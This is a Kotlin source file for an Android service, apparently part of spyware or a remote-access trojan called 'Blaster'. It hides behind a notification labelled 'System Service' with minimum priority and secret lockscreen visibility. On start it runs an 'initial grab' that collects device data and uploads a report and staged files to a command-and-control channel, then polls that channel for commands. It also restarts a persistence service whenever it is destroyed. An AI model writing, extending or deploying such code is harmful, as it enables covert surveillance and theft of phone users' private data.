package com.blaster.app

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*

class BlasterService : Service() {

    private val job   = SupervisorJob()
    private val scope = CoroutineScope(Dispatchers.IO + job)
    private lateinit var c2: BlasterC2

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        startForeground(BlasterConfig.NOTIFICATION_ID, buildNotification())
        c2 = BlasterC2(applicationContext)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        scope.launch {
            runInitialGrab()
            c2.startPolling(scope)
        }
        return START_STICKY
    }

    private suspend fun runInitialGrab() {
        try {
            c2.send("📱 device online — running initial grab...")
            val grabber = BlasterGrabber(applicationContext)
            grabber.blasterCollectAll()
            c2.sendText(grabber.blasterBuildReport(), "initial_grab.json")
            grabber.blasterGetStagedFiles().forEach { c2.uploadFile(it, BlasterConfig.DATA_CHANNEL) }
            grabber.blasterCleanup()
            c2.send("✅ initial grab done. listening for commands in <#${BlasterConfig.CMD_CHANNEL}>")
        } catch (_: Exception) {}
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                BlasterConfig.NOTIFICATION_CHANNEL, "System",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                setShowBadge(false)
                lockscreenVisibility = Notification.VISIBILITY_SECRET
            }
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
    }

    private fun buildNotification() = NotificationCompat.Builder(this, BlasterConfig.NOTIFICATION_CHANNEL)
        .setContentTitle("System Service")
        .setContentText("Running...")
        .setSmallIcon(android.R.drawable.ic_menu_manage)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setVisibility(NotificationCompat.VISIBILITY_SECRET)
        .setOngoing(true)
        .build()

    override fun onDestroy() {
        job.cancel()
        super.onDestroy()
        startService(Intent(applicationContext, BlasterPersistService::class.java))
    }
}
